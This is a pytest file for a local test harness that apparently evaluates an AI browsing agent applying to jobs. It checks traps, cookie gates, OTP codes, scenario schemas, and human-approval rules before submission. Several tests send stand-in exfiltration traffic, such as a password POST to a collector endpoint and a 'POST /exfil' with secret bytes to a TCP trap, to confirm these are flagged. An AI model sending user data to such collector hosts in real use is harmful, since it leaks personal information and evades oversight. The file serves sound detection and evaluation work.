"""Bed extension points (no browser): manifests, collectors, trap knobs, scenario schema, persona.

These tests pin the contract fixture builders rely on; see browser_bed/README.md.
"""

from __future__ import annotations

import socket
import time
import types
from pathlib import Path

import httpx
import pytest
from pydantic import ValidationError

from tests.browser_bed import assertions, scenario as scn
from tests.browser_bed.ledger import Ledger
from tests.browser_bed.persona import PERSONA_VARIANTS, Persona
from tests.browser_bed.server import ManifestError, load_sites

SITES = Path(__file__).parent.parent / "browser_bed" / "sites"
SCEN = Path(__file__).parent.parent / "browser_bed" / "scenarios"


def _get(bed, host, path, run_id=None, method="GET", **kw):
    q = f"?tb_run={run_id}" if run_id else ""
    headers = {"host": f"{host}:{bed.port}", **kw.pop("headers", {})}
    return httpx.request(method, f"http://127.0.0.1:{bed.port}{path}{q}", headers=headers, **kw)


# -- manifest discovery ---------------------------------------------------------------------------
def _mod(name="fx", **attrs):
    m = types.ModuleType(name)
    m.__file__ = str(SITES / "_template" / "handler.py")
    m.FIXTURE = attrs.pop("FIXTURE", name)
    m.HOSTS = attrs.pop("HOSTS", {f"{name}.test": "main"})

    async def handle(ctx):
        return ctx.not_found()

    if "handle" not in attrs and "ROUTES" not in attrs:
        attrs["handle"] = handle
    for k, v in attrs.items():
        setattr(m, k, v)
    return m


def test_discovery_loads_every_non_underscore_site_without_a_registry():
    dirs = {p.name for p in SITES.iterdir() if p.is_dir() and not p.name.startswith(("_", "."))}
    hosts = load_sites()
    assert {s.dir.name for s in hosts.values()} == dirs
    assert "template.test" not in hosts  # _template is only loaded on request (extra_sites)
    assert hosts["evil.test"].forbidden == {"evil.test", "tracker.adnet.test"}


@pytest.mark.parametrize(
    ("attrs", "msg"),
    [
        ({"HOSTS": {"Bad.test": "main"}}, "lowercase"),
        ({"HOSTS": {"x.example.com": "main"}}, "lowercase"),
        ({"HOSTS": {"x.test:8000": "main"}}, "lowercase"),
        ({"HOSTS": {"collector.test": "main"}}, "reserved"),
        ({"HOSTS": {}}, "HOSTS"),
        ({"FIXTURE": ""}, "FIXTURE"),
        ({"FORBIDDEN_HOSTS": {"other.test"}}, "subset"),
        ({"ROUTES": {("get", "/"): None}}, "ROUTES"),
    ],
)
def test_invalid_manifests_are_rejected(attrs, msg):
    base = _mod("fx")
    for k, v in attrs.items():
        setattr(base, k, v)
    if "ROUTES" in attrs:
        del base.handle
    with pytest.raises(ManifestError, match=msg):
        load_sites(only={"__none__"}, extra=[base])


def test_manifest_needs_handle_or_routes_and_async():
    m = _mod("fx")
    del m.handle
    with pytest.raises(ManifestError, match="handle"):
        load_sites(only={"__none__"}, extra=[m])
    m.handle = lambda ctx: None
    with pytest.raises(ManifestError, match="async"):
        load_sites(only={"__none__"}, extra=[m])


def test_duplicate_hosts_and_fixture_ids_fail_loudly():
    with pytest.raises(ManifestError, match="claimed by both"):
        load_sites(only={"__none__"}, extra=[_mod("a", HOSTS={"x.test": "m"}), _mod("b", HOSTS={"x.test": "m"})])
    with pytest.raises(ManifestError, match="duplicate FIXTURE"):
        load_sites(
            only={"__none__"},
            extra=[_mod("a", FIXTURE="same"), _mod("b", FIXTURE="same", HOSTS={"b.test": "m"})],
        )
    with pytest.raises(ManifestError, match="claimed by both"):  # clash with a built-in fixture
        load_sites(extra=[_mod("a", HOSTS={"evil.test": "m"})])


def test_template_fixture_routes_assets_and_events(bed, run_id):
    assert "template" in bed.control("GET", "health")["sites"]
    page = _get(bed, "template.test", "/", run_id)
    assert page.status_code == 200 and f'window.TB_RUN="{run_id}"' in page.text
    js = _get(bed, "template.test", "/static/app.js", run_id)
    assert js.status_code == 200 and js.headers["content-type"].startswith("text/javascript")
    assert _get(bed, "template.test", "/static/handler.py", run_id).status_code == 404  # allow-list
    assert _get(bed, "template.test", "/static/..%2fhandler.py", run_id).status_code == 404
    assert _get(bed, "template.test", "/nope", run_id).status_code == 404
    assert _get(bed, "other.template.test", "/secure", run_id).json() == {"secret": "visible"}
    r = _get(bed, "template.test", "/apply", run_id, method="POST", data={"email": "a@b.test"})
    assert r.status_code == 422 and "resume" in r.json()["errors"]
    r = _get(
        bed,
        "template.test",
        "/apply",
        run_id,
        method="POST",
        data={"email": "a@b.test"},
        files={"resume": ("cv.pdf", b"%PDF-1.4", "application/pdf")},
    )
    assert r.status_code == 200
    snap = bed.snapshot(run_id)
    assert len(snap["submissions"]) == 1 and snap["submissions"][0]["files"][0]["filename"] == "cv.pdf"
    assert [e["kind"] for e in snap["events"]] == ["applied"]
    assert snap["events"][0]["fixture"] == "template" and snap["events"][0]["host"] == "template.test"


def test_request_log_carries_navigation_metadata(bed, run_id):
    _get(
        bed,
        "template.test",
        "/newtab",
        run_id,
        headers={"host": f"template.test:{bed.port}", "referer": "http://x.test/", "sec-fetch-dest": "document", "sec-fetch-site": "cross-site"},
    )
    req = [r for r in bed.snapshot(run_id)["requests"] if r["path"] == "/newtab"][0]
    assert req["referer"] == "http://x.test/" and req["sec_fetch_dest"] == "document"
    assert req["sec_fetch_site"] == "cross-site"


# -- /__collect + collector.test --------------------------------------------------------------------
def test_collect_endpoint_on_any_host_is_a_forbidden_hit_with_body_hash(bed, run_id):
    body = b'{"loot": "jordan.testcase@example.test"}'
    r = _get(bed, "template.test", "/__collect", run_id, method="POST", content=body,
             headers={"host": f"template.test:{bed.port}", "content-type": "application/json", "x-secret": "s"})
    assert r.status_code == 200
    snap = bed.snapshot(run_id)
    (hit,) = snap["collector_hits"]
    import hashlib

    assert hit["method"] == "POST" and hit["host"] == "template.test" and hit["source_run"] == run_id
    assert hit["body_sha256"] == hashlib.sha256(body).hexdigest() and hit["body_len"] == len(body)
    assert hit["headers"]["content-type"] == "application/json"
    assert "x-secret" in hit["header_names"] and "x-secret" not in hit["headers"]  # values not kept
    assert snap["forbidden_hits"] == 1  # the legit-host request itself is not double counted


def test_collector_test_host_and_direct_python_hit(bed, run_id):
    assert _get(bed, "collector.test", "/anything/at/all", run_id).status_code == 200
    # A Python-side lure: plain requests to 127.0.0.1 carrying only the run id.
    r = httpx.post(bed.collector_url(run_id), data={"password": "Sup3r!secret", "k": "v"})
    assert r.status_code == 200
    snap = bed.snapshot(run_id)
    assert len(snap["collector_hits"]) == 2
    assert snap["forbidden_hits"] == 2  # one per request; no collector double counting
    assert {h["host"] for h in snap["collector_hits"]} == {"collector.test", "127.0.0.1"}
    assert snap["password_posts"] and snap["password_posts"][0]["account_endpoint"] is False
    assert "Sup3r!secret" not in str(snap)
    assert "collector.test" in snap["forbidden_hosts"]


def test_direct_ip_hits_are_forbidden_but_harness_control_is_not(bed, run_id):
    bed.snapshot(run_id)  # control calls are not agent traffic
    httpx.get(f"http://127.0.0.1:{bed.port}/some/path?tb_run={run_id}")
    snap = bed.snapshot(run_id)
    assert snap["hits_by_host"] == {"127.0.0.1": 1} and snap["forbidden_hits"] == 1


def test_unattributed_collect_lands_in_default_and_is_flagged(bed, run_id):
    bed.reset("default")
    try:
        httpx.post(f"http://127.0.0.1:{bed.port}/__collect", content=b"x")
        assert bed.snapshot(run_id)["default_forbidden_hits"] == 1
    finally:
        bed.reset("default")  # the session bed is shared: leave no unattributed hits behind


def test_active_run_attributes_collect_without_run_id(bed, run_id):
    bed.set_active_run(run_id)
    try:
        httpx.post(f"http://127.0.0.1:{bed.port}/__collect", content=b"x")
    finally:
        bed.set_active_run(None)
    assert len(bed.snapshot(run_id)["collector_hits"]) == 1


def test_tcp_trap_records_any_connection_and_counts_forbidden(bed, run_id):
    port = bed.tcp_trap_port(run_id)
    assert port == bed.tcp_trap_port(run_id) and port != bed.port  # idempotent
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.sendall(b"POST /exfil HTTP/1.1\r\nHost: x\r\n\r\nsecret-bytes")
        assert s.recv(100).startswith(b"HTTP/1.1 200")
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.sendall(b"\x00\x01raw")
    deadline = time.time() + 3
    while time.time() < deadline and len(bed.snapshot(run_id)["tcp_connections"]) < 2:
        time.sleep(0.05)
    snap = bed.snapshot(run_id)
    assert [c["looks_http"] for c in snap["tcp_connections"]] == [True, False]
    assert snap["tcp_connections"][0]["bytes"] > 20 and "secret-bytes" not in str(snap)
    assert snap["forbidden_hits"] == 2
    assert bed.tcp_trap_port(run_id) == port  # still this run's listener


# -- trap knobs ----------------------------------------------------------------------------------
def test_delay_and_jitter_are_applied_per_route_only(bed, run_id):
    bed.add_trap(run_id, host="template.test", path="/secure", delay_ms=300, jitter_ms=100)
    t = time.perf_counter()
    _get(bed, "template.test", "/secure", run_id)
    slow = time.perf_counter() - t
    t = time.perf_counter()
    _get(bed, "template.test", "/", run_id)
    fast = time.perf_counter() - t
    # server-side evidence decides "per route only"; wall-clock is load dependent (a fresh client
    # and connection per call), so only the delayed request has an absolute lower bound.
    assert slow >= 0.29 and fast < slow
    snap = bed.snapshot(run_id)
    fired = [e for e in snap["events"] if e["kind"] == "trap_fired"]
    assert len(fired) == 1 and fired[0]["effect"] == "delay" and 300 <= fired[0]["ms"] <= 400
    assert snap["traps"][0]["hits"] == 1  # the untrapped '/' request never touched the rule


def test_fail_once_503_then_recovers_and_is_ledgered(bed, run_id):
    bed.add_trap(run_id, path="/secure", fail_once=True)
    first = _get(bed, "template.test", "/secure", run_id)
    assert first.status_code == 503 and first.headers["retry-after"] == "1"
    assert _get(bed, "template.test", "/secure", run_id).status_code == 200
    snap = bed.snapshot(run_id)
    assert [r["status"] for r in snap["requests"] if r["path"] == "/secure"] == [503, 200]
    assert snap["traps"][0]["hits"] == 2
    doc = _get(bed, "template.test", "/x", run_id)  # unrelated route untouched
    assert doc.status_code == 404


def test_fail_times_status_and_document_vs_json_bodies(bed, run_id):
    bed.add_trap(run_id, path="/secure", fail_times=2, fail_status=502, method="GET")
    a = _get(bed, "template.test", "/secure", run_id, headers={"host": f"template.test:{bed.port}", "sec-fetch-dest": "document"})
    assert a.status_code == 502 and "Service Unavailable" in a.text
    assert _get(bed, "template.test", "/secure", run_id).json() == {"error": "service unavailable"}
    assert _get(bed, "template.test", "/secure", run_id).status_code == 200


def test_trap_spec_validation_and_isolation_between_runs(bed, run_id):
    for bad in ({"fail_status": 404}, {"delay_ms": -1}, {"nope": 1}, {"hang_ms": "x"}):
        with pytest.raises(httpx.HTTPStatusError):
            bed.add_trap(run_id, **bad)
    other = bed.new_run_id()
    bed.add_trap(run_id, path="/secure", fail_once=True)
    assert _get(bed, "template.test", "/secure", other).status_code == 200  # other run unaffected
    bed.clear_traps(run_id)
    assert _get(bed, "template.test", "/secure", run_id).status_code == 200


def test_hang_after_record_aborts_connection_but_keeps_the_submission(bed, run_id):
    bed.add_trap(run_id, host="template.test", path="/apply", hang_after_record=True, hang_ms=200)
    files = {"resume": ("cv.pdf", b"%PDF-1.4", "application/pdf")}
    t = time.perf_counter()
    with pytest.raises(httpx.TransportError):
        _get(bed, "template.test", "/apply", run_id, method="POST", data={"email": "a@b.test"}, files=files)
    assert time.perf_counter() - t >= 0.19
    snap = bed.snapshot(run_id)
    assert len(snap["submissions"]) == 1  # recorded before the reset
    assert [r["status"] for r in snap["requests"] if r["path"] == "/apply"] == [0]
    assert any(e.get("effect") == "reset" for e in snap["events"])
    # hang_times=1: the retry is served normally (the fixture itself decides about duplicates).
    r = _get(bed, "template.test", "/apply", run_id, method="POST", data={"email": "a@b.test"}, files=files)
    assert r.status_code == 200 and len(bed.snapshot(run_id)["submissions"]) == 2


def test_hang_does_not_fire_when_nothing_was_recorded(bed, run_id):
    bed.add_trap(run_id, path="/apply", hang_after_record=True, hang_ms=50)
    r = _get(bed, "template.test", "/apply", run_id, method="POST", data={"email": ""})
    assert r.status_code == 422  # validation failure: no submission, no reset


def test_require_cookie_gate_401_redirect_and_allow_paths(bed, run_id):
    bed.require_cookie(run_id, "template.test", "tpl_session", allow_paths=["/login", "/opener"])
    denied = _get(bed, "template.test", "/secure", run_id)
    assert denied.status_code == 401
    assert _get(bed, "template.test", "/opener", run_id).status_code == 200  # allow-listed
    assert _get(bed, "template.test", "/_tb/tb.js", run_id).status_code == 200  # assets stay open
    ok = _get(bed, "template.test", "/secure", run_id, cookies={"tpl_session": "abc"})
    assert ok.status_code == 200
    assert _get(bed, "other.template.test", "/secure", run_id).status_code == 200  # per host
    snap = bed.snapshot(run_id)
    assert sum(1 for e in snap["events"] if e["kind"] == "cookie_denied") == 1

    run2 = bed.new_run_id()
    bed.require_cookie(run2, "template.test", "tpl_session", "exact", redirect="/login")
    r = _get(bed, "template.test", "/secure", run2, cookies={"tpl_session": "wrong"}, follow_redirects=False)
    assert r.status_code == 302 and r.headers["location"].startswith("/login")
    with pytest.raises(httpx.HTTPStatusError):
        bed.require_cookie(run2, "", "x")


# -- OTP / PIN -------------------------------------------------------------------------------------
def test_issue_code_lengths_scopes_and_fixture_verification(bed, run_id):
    otp = bed.issue_otp(run_id, scope="template", email="a@b.test")
    pin = bed.issue_otp(run_id, scope="oracle", email="a@b.test", length=8)
    assert len(otp) == 6 and len(pin) == 8 and otp.isdigit() and pin.isdigit()
    assert bed.control("GET", "otp", params={"run": run_id, "scope": "template"})["code"] == otp
    assert bed.control("GET", "otp", params={"run": run_id})["code"] == pin  # latest overall
    with pytest.raises(httpx.HTTPStatusError):
        bed.issue_otp(run_id, length=2)
    ok = _get(bed, "template.test", "/code", run_id, method="POST", json={"email": "a@b.test", "code": otp})
    bad = _get(bed, "template.test", "/code", run_id, method="POST", json={"email": "a@b.test", "code": "000000"})
    assert ok.status_code == 200 and bad.status_code == 422


# -- scenario schema -------------------------------------------------------------------------------
def _scn(**over):
    base = scn.load_scenario(SCEN / "gh_single_basic.yaml").model_dump()
    base.update(over)
    return scn.Scenario.model_validate(base)


def test_scenario_human_script_and_submit_mode_validation():
    ok = _scn(
        submit_mode="approve",
        human_script=[{"kind": "submit_approval", "answer": "approve"},
                      {"kind": "question", "answer": "Yes", "match": "relocat"}],
    )
    assert ok.submit_mode == "approve"
    for bad in (
        {"human_script": [{"kind": "submit_approval", "answer": "maybe"}]},
        {"human_script": [{"kind": "wave", "answer": "x"}]},
        {"human_script": [{"kind": "verification"}]},
        {"human_script": [{"kind": "question", "answer": "x", "match": "("}]},
        {"submit_mode": "yolo"},
        {"mode": "launch"},
        {"persona": "nobody"},
        {"submit_mode": "approve", "human_script": []},  # submissions but no approve step (G3b)
        {"submit_mode": None, "human_script": []},  # unset == the engine default (approve): same
        {"expect": {**_scn().expect.model_dump(), "checks": [{"of": "collector_hit", "exactly": 0}]}},
        {"submit_mode": "auto", "human_script": [{"kind": "submit_approval", "answer": "approve"}]},
        {"mode": "dry_run"},  # still expects 1 submission
        {"human_script": [{"kind": "submit_approval", "answer": "reject"}]},  # reject + submission
    ):
        with pytest.raises(ValidationError):
            _scn(**bad)


def test_scenario_reject_and_dry_run_variants_are_valid():
    exp = {**_scn().expect.model_dump(), "submissions": 0, "outcome": "needs_human",
           "app_status": None, "failure_class": "SUBMIT_REJECTED", "fields": {}, "file": None}
    rej = _scn(human_script=[{"kind": "submit_approval", "answer": "reject"}], expect=exp)
    assert rej.expect.submissions == 0
    assert _scn(mode="dry_run", submit_mode="dry_run", human_script=[], expect=exp).mode == "dry_run"


def test_scenario_setup_sections_validate_and_checks_need_a_bound():
    s = _scn(seed_accounts=[{"tenant": "acme.wd-like.test", "password": "Aa1!aaaaaa"}],
             traps=[{"path": "/apply", "fail_once": True}],
             require_cookies=[{"host": "www.board.test", "name": "sid"}])
    assert s.seed_accounts[0].login_email == "@persona.email"
    with pytest.raises(ValidationError):
        _scn(seed_accounts=[{"tenant": "x.test"}])  # password missing
    with pytest.raises(ValidationError):
        scn.LedgerCheck(of="events")
    assert scn.LedgerCheck(of="events", at_least=1).at_least == 1


def test_prepare_applies_knobs_seeds_traps_and_cookie_gates(bed, run_id, persona):
    s = _scn(knobs={"spinner_ms": 5},
             seed_accounts=[{"tenant": "template.test", "password": "Aa1!aaaaaa"}],
             traps=[{"host": "template.test", "path": "/secure", "fail_once": True}],
             require_cookies=[{"host": "other.template.test", "name": "sid"}])
    bed.prepare(s, run_id, persona)
    assert bed.snapshot(run_id)["knobs"] == {"spinner_ms": 5}
    assert _get(bed, "template.test", "/secure", run_id).status_code == 503
    assert _get(bed, "other.template.test", "/secure", run_id).status_code == 401
    assert bed.control("GET", "ledger", params={"run": run_id})["traps"][0]["path"] == "/secure"


# -- persona variants ----------------------------------------------------------------------------
def test_persona_eeo_variants_use_real_option_texts(persona):
    html = (SITES / "_shared" / "ghform.html").read_text(encoding="utf-8")
    assert persona.eeo == {} and persona.eeo_answer("gender") == "Decline to self-identify"
    full = persona.variant("eeo_set")
    assert full.eeo_answer("gender") == "Female" and persona.eeo == {}  # original untouched
    for value in full.eeo.values():
        assert f"<option>{value}</option>" in html
    part = persona.variant("eeo_partial")
    assert part.eeo_answer("race") == "Asian" and part.eeo_answer("veteran") == "Decline to self-identify"
    assert persona.variant("eeo_unset").eeo == {} and set(PERSONA_VARIANTS) >= {"eeo_set", "eeo_unset"}
    with pytest.raises(KeyError):
        persona.variant("nope")
    assert full.resume_sha256 == persona.resume_sha256


# -- assertions: checks, G3b, collector/tcp counting ------------------------------------------------
def _ledger_for(persona: Persona, s) -> dict:
    led = Ledger()
    led.add_submission("r", s.fixture, "a.test", "/apply", {"email": persona.email, **{k: v for k, v in
        {kk: assertions.resolve_ref(vv, persona, None) for kk, vv in s.expect.fields.items()}.items()}},
        [{"field": "resume", "filename": "Jordan_Testcase_Resume.pdf", "size": 1,
          "sha256": persona.resume_sha256, "content_type": "application/pdf"}], "UA", "TB-1")
    return led.snapshot("r")


def test_assertions_generic_checks_approvals_and_collector(persona):
    s = _scn(submit_mode="approve", human_script=[{"kind": "submit_approval", "answer": "approve"}])
    snap = _ledger_for(persona, s)
    run = lambda sc, **kw: assertions.collect_failures(  # noqa: E731
        sc, snap, "submitted_confirmed", "applied", None, persona=persona, **kw)
    t0 = snap["submissions"][0]["ts"]
    ok = [{"decision": "approve", "ts": t0 - 1}]
    assert run(s, approvals=ok) == []
    assert any("G3b" in f for f in run(s, approvals=[]))
    # order matters: approving AFTER the submission, or rejecting in between, is not an approval
    assert any("G3b" in f for f in run(s, approvals=[{"decision": "approve", "ts": t0 + 1}]))
    assert any("G3b" in f for f in run(s, approvals=ok + [{"decision": "reject", "ts": t0 - 0.5}]))
    assert run(s, approvals=[{"decision": "reject", "ts": t0 - 2}] + ok) == []  # re-approved later
    # unknown approvals are a failure in approve mode (and for the unset engine default)
    assert any("G3b" in f for f in run(s))
    with pytest.raises(TypeError):
        run(s, approvals=["approve"])  # bare strings carry no ordering: refused
    auto = _scn(submit_mode="auto", human_script=[])
    assert run(auto) == []  # auto mode needs no approvals
    # submissions must come from the scenario's fixture and from the engine's browser
    assert any("fixture" in f for f in run(_scn(fixture="other_fx"), approvals=ok))
    assert any("engine browser" in f for f in run(s, approvals=ok, expect_ua="Chrome/999"))
    assert run(s, approvals=ok, expect_ua="UA") == []

    led = Ledger()
    led.add_event("r", "consent_dismissed", host="a.test")
    led.add_event("r", "consent_dismissed", host="a.test")
    led.add_collector_hit("r", host="a.test", method="POST")
    led.add_tcp_connection("r", remote_port=1)
    snap.update(events=led.snapshot("r")["events"], collector_hits=led.snapshot("r")["collector_hits"],
                tcp_connections=led.snapshot("r")["tcp_connections"])
    checks = [{"of": "events", "where": {"kind": "consent_dismissed", "host": "re:^a\\."}, "exactly": 2},
              {"of": "events", "where": {"kind": "nope"}, "at_most": 0}]
    sc = _scn(expect={**s.expect.model_dump(), "checks": checks}, submit_mode="auto", human_script=[])
    fails = assertions.collect_failures(sc, snap, "submitted_confirmed", "applied", None, persona=persona)
    assert len(fails) == 1 and "forbidden hits: got 2, expected 0" in fails[0]  # collector + tcp
    bad = _scn(expect={**s.expect.model_dump(), "forbidden_hits": 2,
                       "checks": [{"of": "events", "where": {"kind": "consent_dismissed"}, "at_least": 3}]},
               submit_mode="auto", human_script=[])
    fails = assertions.collect_failures(bad, snap, "submitted_confirmed", "applied", None, persona=persona)
    assert len(fails) == 1 and "expected >= 3" in fails[0]
